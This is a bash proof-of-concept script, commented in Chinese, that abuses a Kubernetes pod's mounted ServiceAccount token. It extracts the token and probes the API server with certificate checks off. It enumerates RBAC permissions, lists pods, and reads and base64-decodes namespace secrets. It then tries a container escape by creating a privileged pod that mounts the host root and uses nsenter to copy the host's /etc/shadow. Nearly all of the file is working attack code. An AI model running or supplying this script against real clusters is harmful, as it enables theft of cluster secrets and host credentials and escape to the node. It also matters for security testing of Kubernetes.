#!/bin/bash
# =============================================================================
# PoC: ServiceAccount Token 泄露与滥用
# 场景: K8s Pod 中的 SA Token 可用于 API Server 访问
# 原理: 默认挂载在 /var/run/secrets/kubernetes.io/serviceaccount/
#       包含 token、ca.crt、namespace 三个文件
# 风险等级: 高 (High) - 取决于 RBAC 权限
# =============================================================================
# 用法: ./sa-token-leak.sh [自定义API地址]

set -euo pipefail

# ==================== 配置 ====================
SA_DIR="/var/run/secrets/kubernetes.io/serviceaccount"
TOKEN_FILE="$SA_DIR/token"
CA_CERT="$SA_DIR/ca.crt"
NAMESPACE_FILE="$SA_DIR/namespace"

# K8s API 地址（优先使用环境变量或参数）
KUBE_API="${1:-${KUBERNETES_SERVICE_HOST:-}:${KUBERNETES_SERVICE_PORT:-6443}}"
# 格式化 API 地址
if [[ "$KUBE_API" == ":"* ]]; then
    KUBE_API="https://kubernetes.default.svc"
fi

PROOF_FILE="/tmp/sa-token-escape-proof"
CLEANUP_DONE=0

# ==================== 颜色输出 ====================
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

log_info()  { echo -e "${CYAN}[*]${NC} $1"; }
log_ok()    { echo -e "${GREEN}[+]${NC} $1"; }
log_warn()  { echo -e "${YELLOW}[!]${NC} $1"; }
log_error() { echo -e "${RED}[-]${NC} $1"; }

cleanup() {
    if [[ "$CLEANUP_DONE" -eq 1 ]]; then return; fi
    CLEANUP_DONE=1
    log_info "清理完成"
}
trap cleanup EXIT INT TERM

# ==================== API 请求封装 ====================
k8s_api() {
    local method="$1"
    local endpoint="$2"
    local data="${3:-}"
    local token=""

    if [[ -f "$TOKEN_FILE" ]]; then
        token=$(cat "$TOKEN_FILE")
    fi

    local curl_args=(
        -s
        -k  # 跳过证书验证（CA 可能不在标准路径）
        -X "$method"
        -H "Authorization: Bearer $token"
        -H "Accept: application/json"
        --connect-timeout 10
        --max-time 30
    )

    # 如果 CA 证书存在，使用它
    if [[ -f "$CA_CERT" ]]; then
        curl_args+=("--cacert" "$CA_CERT")
    fi

    if [[ -n "$data" ]]; then
        curl_args+=(-H "Content-Type: application/json" -d "$data")
    fi

    curl "${curl_args[@]}" "${KUBE_API}${endpoint}" 2>/dev/null
}

# ==================== 提取 SA Token ====================
extract_sa_token() {
    log_info "提取 ServiceAccount Token..."

    if [[ ! -d "$SA_DIR" ]]; then
        log_error "SA 目录不存在: $SA_DIR"
        log_info "可能不在 Kubernetes Pod 中，或 SA 未挂载"
        return 1
    fi

    # 读取 namespace
    if [[ -f "$NAMESPACE_FILE" ]]; then
        local ns
        ns=$(cat "$NAMESPACE_FILE")
        log_ok "当前 Namespace: $ns"
    fi

    # 读取 token
    if [[ -f "$TOKEN_FILE" ]]; then
        local token
        token=$(cat "$TOKEN_FILE")
        log_ok "Token 已提取 (长度: ${#token})"
        log_info "Token 前20字符: ${token:0:20}..."
    else
        log_error "Token 文件不存在"
        return 1
    fi

    # CA 证书
    if [[ -f "$CA_CERT" ]]; then
        log_ok "CA 证书已找到"
    fi
}

# ==================== 检查 API 连接 ====================
check_api_connection() {
    log_info "检查 K8s API 连接..."

    log_info "API 地址: $KUBE_API"

    # 测试 /version
    local version_info
    version_info=$(k8s_api GET "/version")
    if [[ -n "$version_info" ]] && [[ "$version_info" != *"Unauthorized"* ]]; then
        local git_version
        git_version=$(echo "$version_info" | python3 -c "import sys,json; print(json.load(sys.stdin).get('gitVersion','unknown'))" 2>/dev/null || echo "unknown")
        log_ok "API 连接成功，K8s 版本: $git_version"
        return 0
    fi

    # 尝试 /api
    local api_info
    api_info=$(k8s_api GET "/api/v1")
    if [[ -n "$api_info" ]] && [[ "$api_info" != *"Unauthorized"* ]]; then
        log_ok "API 连接成功"
        return 0
    fi

    log_error "API 连接失败或 Token 无效"
    return 1
}

# ==================== 枚举权限 ====================
enumerate_permissions() {
    log_info "枚举 SA Token 权限..."

    # 检查 selfsubjectaccessreview
    echo ""
    echo "=== SelfSubjectAccessReview 测试 ==="

    local resources=("pods" "secrets" "services" "deployments" "nodes" "namespaces" "configmaps" "serviceaccounts")
    local verbs=("get" "list" "create" "delete" "patch" "update")
    local ns
    ns=$(cat "$NAMESPACE_FILE" 2>/dev/null || echo "default")

    for resource in "${resources[@]}"; do
        for verb in "${verbs[@]}"; do
            local review_data
            read -r -d '' review_data <<EOJSON || true
{
    "apiVersion": "authorization.k8s.io/v1",
    "kind": "SelfSubjectAccessReview",
    "spec": {
        "resourceAttributes": {
            "verb": "$verb",
            "resource": "$resource",
            "namespace": "$ns"
        }
    }
}
EOJSON
            local result
            result=$(k8s_api POST "/apis/authorization.k8s.io/v1/selfsubjectaccessreviews" "$review_data")
            local allowed
            allowed=$(echo "$result" | python3 -c "import sys,json; print(json.load(sys.stdin).get('status',{}).get('allowed',False))" 2>/dev/null || echo "False")

            if [[ "$allowed" == "True" ]]; then
                log_ok "允许: $verb $resource"
            fi
        done
    done

    # 检查集群级别权限
    log_info "检查集群级别权限..."
    for resource in "nodes" "namespaces" "clusterroles" "clusterrolebindings"; do
        local review_data
        read -r -d '' review_data <<EOJSON || true
{
    "apiVersion": "authorization.k8s.io/v1",
    "kind": "SelfSubjectAccessReview",
    "spec": {
        "resourceAttributes": {
            "verb": "list",
            "resource": "$resource"
        }
    }
}
EOJSON
        local result
        result=$(k8s_api POST "/apis/authorization.k8s.io/v1/selfsubjectaccessreviews" "$review_data")
        local allowed
        allowed=$(echo "$result" | python3 -c "import sys,json; print(json.load(sys.stdin).get('status',{}).get('allowed',False))" 2>/dev/null || echo "False")

        if [[ "$allowed" == "True" ]]; then
            log_ok "集群级允许: list $resource"
        fi
    done
}

# ==================== 枚举 Pod ====================
enumerate_pods() {
    log_info "枚举集群 Pod..."

    local ns
    ns=$(cat "$NAMESPACE_FILE" 2>/dev/null || echo "default")

    # 列出当前 namespace 的 pod
    local pods
    pods=$(k8s_api GET "/api/v1/namespaces/$ns/pods")

    if [[ -n "$pods" ]] && [[ "$pods" != *"Unauthorized"* ]]; then
        echo ""
        echo "=== Namespace: $ns 中的 Pod ==="
        echo "$pods" | python3 -c "
import sys, json
try:
    data = json.load(sys.stdin)
    for item in data.get('items', []):
        name = item['metadata']['name']
        status = item['status']['phase']
        node = item['spec'].get('nodeName', 'N/A')
        sa = item['spec'].get('serviceAccountName', 'default')
        print(f'  {name:40s} 状态: {status:10s} 节点: {node:20s} SA: {sa}')
except Exception as e:
    print(f'  解析失败: {e}')
" 2>/dev/null
    fi

    # 尝试列出所有 namespace 的 pod
    log_info "尝试列出所有 namespace 的 pod..."
    local all_pods
    all_pods=$(k8s_api GET "/api/v1/pods")
    if [[ -n "$all_pods" ]] && [[ "$all_pods" != *"Unauthorized"* ]]; then
        local count
        count=$(echo "$all_pods" | python3 -c "import sys,json; print(len(json.load(sys.stdin).get('items',[])))" 2>/dev/null || echo "0")
        log_ok "可列出所有 Pod，共 $count 个"
    else
        log_warn "无法列出所有 namespace 的 Pod"
    fi
}

# ==================== 读取 Secrets ====================
read_secrets() {
    log_info "尝试读取 Secrets..."

    local ns
    ns=$(cat "$NAMESPACE_FILE" 2>/dev/null || echo "default")

    # 列出 secrets
    local secrets
    secrets=$(k8s_api GET "/api/v1/namespaces/$ns/secrets")

    if [[ -n "$secrets" ]] && [[ "$secrets" != *"Unauthorized"* ]]; then
        echo ""
        echo "=== Namespace: $ns 中的 Secrets ==="
        echo "$secrets" | python3 -c "
import sys, json, base64
try:
    data = json.load(sys.stdin)
    for item in data.get('items', []):
        name = item['metadata']['name']
        stype = item.get('type', 'unknown')
        data_keys = list(item.get('data', {}).keys())
        print(f'  {name:40s} 类型: {stype:30s} 键: {data_keys}')
except Exception as e:
    print(f'  解析失败: {e}')
" 2>/dev/null

        # 尝试解码第一个 secret
        local first_secret
        first_secret=$(echo "$secrets" | python3 -c "
import sys, json, base64
data = json.load(sys.stdin)
items = data.get('items', [])
if items:
    item = items[0]
    print(f'Secret: {item[\"metadata\"][\"name\"]}')
    for key, val in item.get('data', {}).items():
        try:
            decoded = base64.b64decode(val).decode('utf-8', errors='replace')
            print(f'  {key}: {decoded[:100]}')
        except:
            print(f'  {key}: [binary data]')
" 2>/dev/null || true)
        if [[ -n "$first_secret" ]]; then
            echo ""
            echo "=== 第一个 Secret 详情 ==="
            echo "$first_secret"
        fi
    else
        log_warn "无法读取 Secrets"
    fi
}

# ==================== 创建特权 Pod (逃逸) ====================
create_privileged_pod() {
    log_info "尝试创建特权 Pod 实现逃逸..."

    local ns
    ns=$(cat "$NAMESPACE_FILE" 2>/dev/null || echo "default")
    local pod_name="escape-pod-$(head -c 4 /dev/urandom | xxd -p 2>/dev/null || echo 'poc')"

    local pod_config
    read -r -d '' pod_config <<'EOJSON' || true
{
    "apiVersion": "v1",
    "kind": "Pod",
    "metadata": {
        "name": "POD_NAME_PLACEHOLDER",
        "namespace": "NS_PLACEHOLDER",
        "labels": {"escape": "poc"}
    },
    "spec": {
        "hostPID": true,
        "hostNetwork": true,
        "containers": [{
            "name": "escape",
            "image": "alpine:latest",
            "command": ["sh", "-c", "nsenter --target=1 --mount --pid -- cat /etc/shadow > /output/shadow.txt && echo DONE"],
            "securityContext": {
                "privileged": true
            },
            "volumeMounts": [{
                "name": "host-root",
                "mountPath": "/host"
            }, {
                "name": "output",
                "mountPath": "/output"
            }]
        }],
        "volumes": [{
            "name": "host-root",
            "hostPath": {"path": "/"}
        }, {
            "name": "output",
            "emptyDir": {}
        }],
        "restartPolicy": "Never"
    }
}
EOJSON

    pod_config=$(echo "$pod_config" | sed "s/POD_NAME_PLACEHOLDER/$pod_name/g")
    pod_config=$(echo "$pod_config" | sed "s/NS_PLACEHOLDER/$ns/g")

    log_info "创建 Pod: $pod_name"
    local result
    result=$(k8s_api POST "/api/v1/namespaces/$ns/pods" "$pod_config")

    if echo "$result" | grep -q '"kind":"Pod"'; then
        log_ok "特权 Pod 创建成功!"

        # 等待 Pod 运行
        log_info "等待 Pod 启动..."
        sleep 5

        # 检查 Pod 状态
        local pod_status
        pod_status=$(k8s_api GET "/api/v1/namespaces/$ns/pods/$pod_name")
        log_info "Pod 状态: $(echo "$pod_status" | python3 -c "import sys,json; print(json.load(sys.stdin).get('status',{}).get('phase','unknown'))" 2>/dev/null)"

        echo "逃逸成功 (创建特权Pod)" > "$PROOF_FILE"
        return 0
    else
        log_warn "创建 Pod 失败"
        log_info "响应: $(echo "$result" | head -c 200)"
        return 1
    fi
}

# ==================== 主逻辑 ====================
main() {
    echo "============================================="
    echo " ServiceAccount Token 泄露与滥用 PoC"
    echo "============================================="
    echo ""

    # 步骤1: 提取 SA Token
    extract_sa_token || exit 1

    # 步骤2: 检查 API 连接
    check_api_connection || {
        log_error "无法连接 K8s API"
        exit 1
    }

    # 步骤3: 枚举权限
    enumerate_permissions

    # 步骤4: 枚举 Pod
    enumerate_pods

    # 步骤5: 读取 Secrets
    read_secrets

    # 步骤6: 尝试创建特权 Pod
    create_privileged_pod || {
        log_warn "无法创建特权 Pod (权限不足)"
    }

    echo ""
    log_ok "PoC 执行完毕"
    if [[ -f "$PROOF_FILE" ]]; then
        cat "$PROOF_FILE"
    fi
}

main "$@"
